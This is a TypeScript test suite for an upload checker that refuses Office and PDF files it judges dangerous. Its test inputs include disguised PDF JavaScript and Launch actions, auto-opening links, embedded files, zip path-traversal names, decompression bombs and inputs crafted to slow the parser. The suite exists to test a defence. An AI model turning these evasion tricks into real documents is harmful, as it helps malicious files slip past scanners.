      '<?xml version="1.0" encoding="ISO-8859-1"?>',
      '<?xml version="1.0" encoding="US-ASCII"?>',
      '\uFEFF<?xml version="1.0" encoding="UTF-16"?>',
      '<?xml encoding="UTF-7"?>',
      '\n<?xml version="1.0"?>',
    ]) {
      expect(refusalOfChatFile(officeFile('docx', [part(head)]), docx), head).toBe('broken');
    }
    for (const head of [
      '',
      '<?xml version="1.0"?>',
      '<?xml version="1.0" encoding="utf-8" standalone="yes"?>',
      "\uFEFF<?xml version='1.0' encoding='UTF-8' standalone='no' ?>",
      '<?xml-stylesheet href="a"?>',
    ]) {
      expect(refusalOfChatFile(officeFile('docx', [part(head)]), docx), head).toBeNull();
    }
    const latin = { name: 'word/header1.xml', bytes: Buffer.from('<x>\xe9</x>', 'latin1') };
    expect(refusalOfChatFile(officeFile('docx', [latin]), docx)).toBe('broken');
    const own = { name: 'word/header1.xml', text: '<!DOCTYPE x [<!ENTITY a "DDE">]><x/>' };
    expect(refusalOfChatFile(officeFile('docx', [own]), docx)).toBe('broken');
    // A picture is not read as a text.
    const picture = { name: 'word/media/1.png', bytes: Buffer.from([0xff, 0, 0xfe]) };
    expect(refusalOfChatFile(officeFile('docx', [picture]), docx)).toBeNull();
  });

  const ACTIONS = [
    ['<</S/JavaScript/JS(app.alert\\(1\\))>>', 'macros'],
    ['<</S /Rendition /JS (a)>>', 'macros'],
    ['<</S/Launch/F(a.exe)>>', 'macros'],
    ['<</S/L#61unch/F(a.exe)>>', 'macros'],
    ['<</Type/Annot/Subtype/RichMedia>>', 'macros'],
    ['<</Type /EmbeddedFile>>', 'embedded'],
    ['<</EmbeddedFiles 9 0 R>>', 'embedded'],
    ['<</Type/Filespec/EF<</F 9 0 R>>>>', 'embedded'],
    ['<</Type/3D/OnInstantiate 9 0 R>>', 'macros'],
    ['<</XFA[(form)9 0 R]/Fields[]>>', 'macros'],
    ['<</S/GoToR/F(a.pdf)/D[0/Fit]>>', 'outside_link'],
    ['<</S/GoToE/F(a.pdf)>>', 'outside_link'],
    ['<</S/SubmitForm/F(https://example.test)>>', 'outside_link'],
    ['<</S/ImportData/F(a.fdf)>>', 'outside_link'],
  ] as const;

  it('refuses a PDF with a script, a program to start, a player or another file in it', () => {
    for (const [object, reason] of ACTIONS) {
      expect(refusalOfChatFile(pdfFile({ objects: [object] }), PDF), object).toBe(reason);
    }
    // Between bytes that are no text, and inside what says it is a stream.
    const binary = Buffer.concat([
      Buffer.from('<</S/Rendition/A %'),
      Buffer.alloc(30, 0xfe),
      Buffer.from('\n/JS'),
      Buffer.from('(\xfe\xff\x00a)>>', 'latin1'),
    ]);
    expect(refusalOfChatFile(pdfFile({ objects: [binary] }), PDF)).toBe('macros');
    const hidden = '<</Length 60>>stream\n9 0 obj<</S/JavaScript/JS(a)>>endobj\nendstream';
    expect(refusalOfChatFile(pdfFile({ objects: [hidden] }), PDF)).toBe('macros');
  });

  it('refuses the same in an object stream of a PDF', () => {
    for (const [object, reason] of ACTIONS) {
      const bytes = pdfFile({ packed: ['<</Type/Font>>', object] });
      expect(bytes.includes(object.slice(2, 12)), object).toBe(false);
      expect(refusalOfChatFile(bytes, PDF), object).toBe(reason);
    }
    const script = ['<</S/JavaScript/JS(a)>>'];
    for (const dictionary of [
      '<</Type/Obj#53tm/N 1/First 6/Filter/Fl>>',
      '<</N 1/First 6/Filter[/FlateDecode]>>',
      '<</Type 9 0 R/N 1/First 6/Filter/FlateDecode/DecodeParms null>>',
      '<</X(7 0 obj)/Type/ObjStm/N 1/First 6/Filter/FlateDecode>>%stream\n ',
      '<</X[1 (a\\)>>) <</Y<41>>>]/Type/ObjStm/N 1/First 6/Filter/FlateDecode/Length 9 0 R>>',
    ]) {
      expect(refusalOfChatFile(pdfFile({ packed: script, dictionary }), PDF), dictionary).toBe(
        'macros',
      );
    }
  });

  it('refuses a PDF that opens an address by itself, and lets a link be a link', () => {
    const uri = '<</S/URI/URI(https://example.test/)>>';
    const cases = [
      [`<</OpenAction${uri}>>`],
      ['<</OpenAction 4 0 R>>', uri],
      ['<</OpenAction 4 %a\n 0 R>>', uri],
      ['<</OpenAction<</S/GoTo/D[3 0 R/Fit]/Next 4 0 R>>>>', `[5 0 R]`, uri],
      ['<</Type/Page/AA<</O 4 0 R>>>>', uri],
      ['<</Type/Page/AA 4 0 R>>', `<</PO ${uri}>>`],
      ['<</Annots[<</Subtype/Widget/AA<</Fo 4 0 R>>>>]>>', uri],
      ['<</OpenAction<</S 4 0 R/URI(https://example.test/)>>>>', '/URI'],
      [`<<5/OpenAction${uri}>>`],
      ['<</OpenAction 4 0 R>>', '<</S/GoTo>>', `endobj 4 0 obj${uri}`],
    ];
    for (const objects of cases) {
      expect(refusalOfChatFile(pdfFile({ objects }), PDF), objects[0]).toBe('outside_link');
    }
    // One half in an object stream, and both.
    expect(
      refusalOfChatFile(pdfFile({ objects: ['<</OpenAction 100 0 R>>'], packed: [uri] }), PDF),
    ).toBe('outside_link');
    expect(refusalOfChatFile(pdfFile({ packed: ['<</AA<</WC 101 0 R>>>>', uri] }), PDF)).toBe(
      'outside_link',
    );
    // Written in other letters, and beside bytes that are no text.
    for (const name of ['/Open#41ction', '/B(\xff\xfe)/OpenAction']) {
      const object = `<<${name}${uri}>>`;
      expect(refusalOfChatFile(pdfFile({ objects: [object] }), PDF), name).toBe('outside_link');
      expect(refusalOfChatFile(pdfFile({ packed: [object] }), PDF), name).toBe('outside_link');
    }
    // The action stands where this reading does not come to it, and a viewer may.
    expect(refusalOfChatFile(pdfFile({ objects: [`<</A(/OpenAction${uri}`] }), PDF)).toBe('broken');
    const fine = [
      ['<</OpenAction[3 0 R/Fit]>>', uri],
      ['<</OpenAction<</S/GoTo/D[4 0 R/XYZ null null 0]>>>>', `<</Type/Page/Annots[5 0 R]>>`],
      ['<</Subtype/Link/A<</S/URI/URI(https://example.test/)>>>>'],
      ['<</Type/Page/AA<</O<</S/GoTo/D[3 0 R/Fit]>>>>>>', uri],
    ];
    for (const objects of fine) {
      expect(refusalOfChatFile(pdfFile({ objects, packed: objects }), PDF), objects[0]).toBeNull();
    }
  });

  it('refuses a name in an address too, as an object can begin in the middle of one', () => {
    for (const [name, reason] of [
      ['JavaScript', 'macros'],
      ['Launch', 'macros'],
      ['SubmitForm', 'outside_link'],
      ['FileAttachment', 'embedded'],
    ] as const) {
      const address = `(http://example.test/${name} is here)`;
      const packed = ['<</Subtype/Link/A<</S 101 0 R/F(a)>>>>', address];
      const bytes = pdfFile({ packed, into: address.indexOf(`/${name}`) });
      expect(refusalOfChatFile(bytes, PDF), name).toBe(reason);
      const link = `<</S/URI/URI(https://example.test/docs/${name})>>`;
      expect(refusalOfChatFile(pdfFile({ objects: [link] }), PDF), name).toBe(reason);
      // Outside an object stream, where the list of all objects can point into a text.
      const text = `(http://example.test/9 0 obj/${name} endobj)`;
      expect(refusalOfChatFile(pdfFile({ objects: [text] }), PDF), name).toBe(reason);
    }
    const uri = '(<</S/URI/URI(https://example.test/)>>)';
    const packed = ['<</OpenAction 101 0 R>>', uri];
    expect(refusalOfChatFile(pdfFile({ packed, into: 1 }), PDF)).toBe('outside_link');
  });

  it('refuses an object stream with a short name for how it is packed, or a key that stands twice', () => {
    const packed = ['<</Type/Font>>'];
    const start = '<</Type/ObjStm/N 1/First 6';
    for (const rest of [
      '/Filter/FlateDecode/DP<</Predictor 12/Columns 4>>',
      '/Filter/FlateDecode/DecodeParms null/DP<</Predictor 12/Columns 4>>',
      '/Filter/FlateDecode/DecodeParms<<>>/DP<</Predictor 12/Columns 4>>',
      '/Filter/FlateDecode/DecodeParms[<<>>]/D#50 null',
      '/Filter/FlateDecode/DecodeParms<<>>/DecodeParms<<>>',
      '/F/FlateDecode',
      '/Filter/FlateDecode/F/ASCIIHexDecode',
      '/Filter/FlateDecode/Filter/FlateDecode',
      '/Filter/FlateDecode/First 6',
      '/Filter/FlateDecode/N 1',
      '/Filter/FlateDecode/Type/ObjStm',
    ]) {
      const bytes = pdfFile({ packed, dictionary: `${start}${rest}>>` });
      expect(refusalOfChatFile(bytes, PDF), rest).toBe('broken');
    }
    const fine = `${start}/Filter/FlateDecode/DecodeParms null>>`;
    expect(refusalOfChatFile(pdfFile({ packed, dictionary: fine }), PDF)).toBeNull();
  });

  it('refuses a PDF with a name that only some viewers read as one of these', () => {
    const next = '(\xfe\xff\x00a)';
    for (const [object, reason] of [
      [`<</S/JavaScri#7zt/JS${next}>>`, 'macros'],
      [`<</Names<</JavaScri#7zt<</Names[(a)<</S/JavaScri#7zt/JS${next}>>]>>>>>>`, 'macros'],
      ['<</S/JavaScript#/A 1>>', 'macros'],
      ['<</S/JavaScript#0/A 1>>', 'macros'],
      ['<</S/JavaScript#00/A 1>>', 'macros'],
      [`<</S/JavaScript#00${'a'.repeat(60)}/A 1>>`, 'macros'],
      ['<</S/Java#00Script/A 1>>', 'macros'],
      ['<</S/#zzaunch/F(a)>>', 'macros'],
      ['<</S/L#aunch/F(a)>>', 'macros'],
      ['<</S/#4c#6#75nch/F(a)>>', 'macros'],
      ['<</Embedded#4zile 9 0 R>>', 'embedded'],
      ['<</E#4z<</F 9 0 R>>>>', 'embedded'],
      ['<</F<</F#5z/UR#4z/F(https://example.test/a)>>>>', 'outside_link'],
    ] as const) {
      expect(refusalOfChatFile(pdfFile({ objects: [object] }), PDF), object).toBe(reason);
      expect(refusalOfChatFile(pdfFile({ packed: [object] }), PDF), object).toBe(reason);
    }
    const uri = '<</S/URI/URI(https://example.test/)>>';
    for (const object of [
      `<</O#7zenAction${uri}>>`,
      `<</Type/Page/AA<</#4z${uri}/O<</S/GoTo/D[3 0 R/Fit]>>>>>>`,
      `<</Type/Page/A#4z<</O${uri}>>>>`,
      '<</OpenAction<</S/UR#4z/URI(https://example.test/)>>>>',
      `<</OpenAction<</S/GoTo/N#6zxt${uri}>>>>`,
    ]) {
      expect(refusalOfChatFile(pdfFile({ objects: [object] }), PDF), object).toBe('outside_link');
      expect(refusalOfChatFile(pdfFile({ packed: [object] }), PDF), object).toBe('outside_link');
    }
    const packed = ['<</Type/Font>>'];
    for (const rest of [
      '/Filter/FlateDecode/DecodeParms<</#5zredictor 12/Columns 4>>',
      '/Filter/FlateDecode/Decode#5zarms<</Predictor 12/Columns 4>>',
      '/Filter/FlateDecode/D#5z<</Predictor 12/Columns 4>>',
      '/Filter/FlateDecod#6z',
      '/Filt#6zr/LZWDecode/Filter/FlateDecode',
      '/Filter/FlateDecode/#zz 1',
    ]) {
      for (const start of [
        '/Type/ObjStm/First 6',
        '/Type/Obj#5ztm/First 6',
        '/Type/ObjStm/Fi#7zst 6',
      ]) {
        const dictionary = `<<${start}/N 1${rest}>>`;
        expect(refusalOfChatFile(pdfFile({ packed, dictionary }), PDF), dictionary).toBe('broken');
      }
    }
    const fine = [
      '<</Type/Font/BaseFont/C#/Name/Item#1/X/#>>',
      '<</ColorSpace<</Spot#z1 5 0 R>>/S/Java#zzScripting>>',
      '<</OpenAction[3 0 R/Fit]/Title/A#00>>',
      '<</S/Launch#20Pad>>',
    ];
    expect(refusalOfChatFile(pdfFile({ objects: fine, packed: fine }), PDF)).toBeNull();
  });

  it('refuses a PDF whose first action can be read in two ways', () => {
    const uri = '<</S/URI/URI(https://example.test/)>>';
    for (const objects of [
      ['<</OpenAction<</S/URI/S/GoTo/URI(https://example.test/)>>>>'],
      ['<</OpenAction<</S/GoTo/Next 4 0 R/Next null>>>>', uri],
      ['<</OpenAction 000000000000000000004 0 R>>', uri],
      ['<</OpenAction 4 000000000000000000000 R>>', uri],
      ['<</OpenAction +4 0 R>>', uri],
      ['<</OpenAction 4\xff0\xffR>>', uri],
      ['<</OpenAction%\n%a\n4 0 R>>', uri],
      // The later of two with one number only leads on to another.
      ['<</OpenAction 4 0 R>>', '<</S/GoTo>>', uri, 'endobj 4 0 obj 5 0 R'],
      ['<</OpenAction 4 0 R>>', '<</S/GoTo>>', `endobj 4.0 0 obj${uri}`],
    ]) {
      expect(refusalOfChatFile(pdfFile({ objects }), PDF), objects[0]).toMatch(
        /^(?:outside_link|broken)$/u,
      );
    }
    for (const object of [
      `<</A${'['.repeat(70)}${']'.repeat(70)}/B(\xff)/OpenAction\xff${uri}>>`,
      `<</A endobj/B(\xff)/OpenAction ${uri}>>`,
    ]) {
      expect(refusalOfChatFile(pdfFile({ objects: [object] }), PDF)).toBe('broken');
    }
  });

  it('refuses a PDF that takes a part of itself from an address', () => {
    const file = '<</FS/URL/F(https://example.test/a)>>';
    for (const objects of [
      [`<</Subtype/Image/Filter/DCTDecode/F${file}/Length 0>>stream\n\nendstream`],
      [`<</S/Rendition/OP 0/R<</S/MR/C<</S/MCD/D${file}>>>>>>`],
      ['<</F<</FS%\n/U#52L/F(https://example.test/a)>>>>'],
      ['<</F<</FS 4 0 R/F(https://example.test/a)>>>>', '/URL'],
    ]) {
      expect(refusalOfChatFile(pdfFile({ objects }), PDF), objects[0]).toBe('outside_link');
      expect(refusalOfChatFile(pdfFile({ packed: objects }), PDF), objects[0]).toBe('outside_link');
    }
  });

  it('refuses another file in a PDF beside bytes that are no text', () => {
    const object = '<</F(\xfe\xff\x00a)/EF<</F 9 0 R>>/UF(\xfe\xff\x00a)>>';
    expect(refusalOfChatFile(pdfFile({ objects: [object] }), PDF)).toBe('embedded');
    expect(refusalOfChatFile(pdfFile({ packed: [object] }), PDF)).toBe('embedded');
  });

  it('refuses an object stream whose dictionary hides behind something that is no key', () => {
    const packed = ['<</S/JavaScript/JS(a)>>'];
    const rest = '/N 1/First 6/Filter/FlateDecode>>';
    for (const dictionary of [
      `<</T(stream) 5/Type/ObjStm${rest}`,
      `<</T(stream)}/Type/ObjStm${rest}`,
      `<<{%stream\n/Type/ObjStm${rest}`,
      `<</stream{/Type/ObjStm${rest}`,
      `<</T(stream) 5${rest}`,
      `<</T(endobj)]/Type/Obj#53tm${rest}`,
      `<</T/Type/ObjStm${rest}`,
      `<</T<</A(>>) 5>>/Type/ObjStm${rest}`,
      `<</T(\\)/Type/ObjStm${rest}`,
      `<</T[1 2>>/Type/ObjStm${rest}`,
    ]) {
      expect(refusalOfChatFile(pdfFile({ packed, dictionary }), PDF), dictionary).toBe('broken');
    }
    // Something odd in what is no object stream does no harm.
    const fine = ['<</Type/Font 5/Name/A>>', '<</Length 1}>>stream\na\nendstream'];
    expect(refusalOfChatFile(pdfFile({ objects: fine }), PDF)).toBeNull();
  });

  it('takes an object stream that states a smaller window than it uses', () => {
    const far = Array.from({ length: 20_000 }, (_, n) => String((n * 7919) % 100_003)).join(' ');
    const bytes = pdfFile({ packed: [`(${far}${far.slice(0, 5_000)})`] });
    const start = bytes.indexOf('stream\r\n') + 'stream\r\n'.length;
    expect(bytes.readUInt16BE(start)).toBe(0x789c);
    bytes.writeUInt16BE(0x1819, start);
    expect(refusalOfChatFile(bytes, PDF)).toBeNull();
  });

  it('refuses a PDF whose objects it cannot read', () => {
    const packed = ['<</Type/Font>>'];
    const harmless = deflateSync(Buffer.from('1 0 <<>>')).toString('latin1');
    expect(harmless).not.toMatch(/[\r\n]/u);
    for (const dictionary of [
      '<</Type/ObjStm/N 1/First 6>>',
      '<</Type/ObjStm/N 1/First 6/Filter/LZWDecode>>',
      '<</Type/ObjStm/N 1/First 6/Filter 9 0 R>>',
      '<</Type/ObjStm/N 1/First 6/Filter[/ASCIIHexDecode/FlateDecode]>>',
      '<</Type/ObjStm/N 1/First 6/Filter/FlateDecode/DecodeParms 9 0 R>>',
      '<</Type/ObjStm/N 1/First 6/Filter/FlateDecode/DecodeParms<</Predictor 12>>>>',
      '<</Type/ObjStm/N 1/First 6/Filter/FlateDecode/F(a)>>',
      '<</Type/ObjStm/N 1/First 6/Filter/FlateDecode/Filter/Crypt>>',
      '<</X } /Type/ObjStm/N 1/First 6/Filter/FlateDecode>>',
      '<</Type/ObjStm/N 1/First 6/Filter/FlateDecode>>stream\nno',
      // Something that can be unpacked before the end of the line, after which a viewer begins.
      `<</Type/ObjStm/N 1/First 6/Filter/FlateDecode>>stream ${harmless}\n%`,
    ]) {
      expect(refusalOfChatFile(pdfFile({ packed, dictionary }), PDF), dictionary).toBe('broken');
    }
    expect(refusalOfChatFile(pdfFile({ trailer: '/Encrypt 9 0 R' }), PDF)).toBe('encrypted');
    const bomb = ['0'.repeat(33 * 1024 * 1024)];
    expect(refusalOfChatFile(pdfFile({ packed: bomb }), PDF)).toBe('too_large');
    const far = `${' '.repeat(9 * 1024 * 1024)}<</Type/ObjStm/N 1/First 6/Filter/FlateDecode>>`;
    expect(refusalOfChatFile(pdfFile({ packed, dictionary: far }), PDF)).toBe('too_large');
  });

  it('takes a PDF that only looks like one of these', () => {
    const packed = [
      '<</Type/Font/BaseFont/JSans>>',
      '<</S/URI/URI(https://example.test/docs/JavaScript-guide)>>',
      '<</S/URI/URI(https://example.test/Launch.html)>>',
      '<</S/URI/URI(https://example.test/?a=JavaScript)>>',
      '<</FS/Win/AA(a)>>',
      '<</Type/Outlines/First 5 0 R/Last 6 0 R>>',
      '<</Title(JavaScript and JS)>>',
    ];
    const picture = Buffer.concat([
      Buffer.from('<</Subtype/Image/Filter/DCTDecode/Length 40>>stream\n'),
      Buffer.alloc(20, 0x81),
      Buffer.from('/JS(\x9c', 'latin1'),
      Buffer.alloc(20, 0x81),
      Buffer.from('\nendstream'),
    ]);
    const objects = [...packed, picture, '<</First 5 0 R/AP<</N 6 0 R>>>>'];
    expect(refusalOfChatFile(pdfFile({ objects, packed }), PDF)).toBeNull();
    expect(refusalOfChatFile(pdfFile(), PDF)).toBeNull();
  });

  it('refuses an encrypted document', () => {
    const main = { name: 'word/document.xml', text: '<x/>', flags: 1 };
    expect(refusalOfChatFile(zipOf([typesPart('docx'), main]), docx)).toBe('encrypted');
    // A password makes the whole file another container.
    const container = Buffer.from('d0cf11e0a1b11ae1', 'hex');
    expect(refusalOfChatFile(container, docx)).toBe('bad_type');
  });

  it('unpacks no more than its limits, whatever the zip says about itself', () => {
    const bomb = relationsPart(RELS, ' '.repeat(3 * 1024 * 1024));
    expect(refusalOfChatFile(officeFile('docx', [bomb]), docx)).toBe('too_large');
    expect(refusalOfChatFile(officeFile('docx', [{ ...bomb, claimedSize: 10 }]), docx)).toBe(
      'too_large',
    );
    const many = Array.from({ length: 10 }, (_, n) =>
      relationsPart(`word/_rels/a${String(n)}.xml.rels`, ' '.repeat(1_900_000)),
    );
    expect(refusalOfChatFile(officeFile('docx', many), docx)).toBe('too_large');
    const claims = [1, 2].map((n) => ({
      name: `word/media/${String(n)}.png`,
      text: 'x',
      claimedSize: 300 * 1024 * 1024,
    }));
    expect(refusalOfChatFile(officeFile('docx', claims), docx)).toBe('too_large');
    const parts = Array.from({ length: 10_001 }, (_, n) => ({
      name: `word/media/${String(n)}`,
      text: '',
    }));
    expect(refusalOfChatFile(officeFile('docx', parts), docx)).toBe('too_large');
  });

  it('refuses a zip in which many parts share one packed block', () => {
    const many = officeFile('docx', [
      { name: 'word/a.xml', text: '<a/>' },
      { name: 'word/b.xml', text: '<b/>' },
    ]);
    const [first, second] = ['word/a.xml', 'word/b.xml'].map((name) => many.indexOf(name) - 30);
    expect(refusalOfChatFile(many, docx)).toBeNull();
    // The first part states an extra field that reaches over the head of the second.
    const all = Buffer.from(many);
    all.writeUInt16LE((second ?? 0) - (first ?? 0), (first ?? 0) + 28);
    expect(refusalOfChatFile(all, docx)).toBe('broken');
  });

  it('refuses a zip that two programs could read in two ways', () => {
    const good = officeFile('docx');
    expect(refusalOfChatFile(good.subarray(0, good.length - 30), docx)).toBe('broken');
    expect(refusalOfChatFile(Buffer.concat([good, Buffer.from('more')]), docx)).toBe('broken');
    for (const part of [
      { name: 'word/a.xml', localName: 'word/b.xml', text: 'x' },
      { name: 'WORD/document.xml', text: 'x' },
      { name: '../a.xml', text: 'x' },
      { name: '/a.xml', text: 'x' },
      { name: 'word\\a.xml', text: 'x' },
    ]) {
      expect(refusalOfChatFile(officeFile('docx', [part]), docx), part.name).toBe('broken');
    }
    const types = '<!DOCTYPE Types [<!ENTITY a "b">]><Types/>';
    const own = { name: '[Content_Types].xml', text: types };
    const main = { name: 'word/document.xml', text: '<x/>' };
    expect(refusalOfChatFile(zipOf([own, main]), docx)).toBe('broken');
    const wide = { name: '[Content_Types].xml', bytes: Buffer.from('<Types/>', 'utf16le') };
    expect(refusalOfChatFile(zipOf([wide, main]), docx)).toBe('broken');
  });

  it('reads a part made to take long in no time', () => {
    const started = performance.now();
    for (const text of [
      '<Relationship '.repeat(140_000),
      `<Relationship ${'a'.repeat(1_900_000)}`,
      `<Relationship ${'a'.repeat(1_900_000)}/>`,
      `<Relationship ${'a="'.repeat(600_000)}/>`,
      `<Relationship a${' '.repeat(1_900_000)}/>`,
      '&'.repeat(1_900_000),
      '<!--'.repeat(400_000),
      `<Relationship${' a="b"'.repeat(300_000)}/>`,
    ]) {
      const file = officeFile('docx', [relationsPart(RELS, text)]);
      expect([null, 'broken']).toContain(refusalOfChatFile(file, docx));
    }
    const large = 8_000_000;
    for (const text of [
      '<w:instrText>'.repeat(large / 13),
      `<w:instrText>${'<!-- '.repeat(large / 5)}`,
      `<w:fldChar w:fldCharType="begin"/>a<w:instrText>a </w:instrText>`.repeat(large / 65),
      `<w:instrText>${'&'.repeat(large)}</w:instrText>`,
    ]) {
      const part = { name: 'word/header1.xml', text };
      expect([null, 'broken']).toContain(refusalOfChatFile(officeFile('docx', [part]), docx));
    }
    for (const text of [
      '/'.repeat(large),
      '/#'.repeat(large / 2),
      '/AA%'.repeat(large / 4),
      `${'/AA%'.repeat(large / 8)}\n9${' '.repeat(large / 2)}`,
      `(https://${'/JS'.repeat(large / 3)}`,
      'obj<<'.repeat(large / 5),
      'obj%'.repeat(large / 4),
      'obj<</First 1/N('.repeat(large / 16),
      'obj<<}'.repeat(large / 6),
      `obj${'<</A'.repeat(large / 4)}`,
      `obj${'['.repeat(large)}`,
      '1 0 obj<</Type/ObjStm/N 1/First 6/Filter/FlateDecode>>stream\n'.repeat(large / 64),
    ]) {
      const refusal = refusalOfChatFile(pdfFile({ objects: [text] }), PDF);
      expect([null, 'broken', 'too_large', 'macros']).toContain(refusal);
    }
    expect(performance.now() - started).toBeLessThan(20_000);
  }, 30_000);

  // Each of these took ten seconds and more where a place was read again for every sign in it.
  const many = 160_000;
  it.each([
    ['a formula of brackets', xlsx, () => tableFile(`<f>|${'['.repeat(many)}</f>`)],
    ['relations of nothing but <', docx, () => textFile(RELS, '<'.repeat(many))],
    [
      'fields in one with a long instruction',
      docx,
      () =>
        textFile(
          'word/header1.xml',
          `${mark('begin')}${run(`X${' '.repeat(1_300_000)}`)}${field(run('x')).repeat(16_000)}`,
        ),
    ],
    [
      'dictionaries that begin and never end',
      PDF,
      () => Buffer.from(`%PDF-1.7\n${'obj<</A<stream '.repeat(250_000)}`),
    ],
  ])('reads %s in no time', (_, type, make) => {
    const file = make();
    const started = performance.now();
    refusalOfChatFile(file, type);
    expect(performance.now() - started).toBeLessThan(3_000);
  });

  it('takes no more attributes in one tag than a document has', () => {
    const tag = (count: number) =>
      `<Relationship ${Array.from({ length: count }, (_, n) => `a${String(n)}="b"`).join(' ')}/>`;
    const refusal = (count: number) =>
      refusalOfChatFile(officeFile('docx', [relationsPart(RELS, tag(count))]), docx);
    expect(refusal(200)).toBeNull();
    expect(refusal(300)).toBe('broken');
  });
});
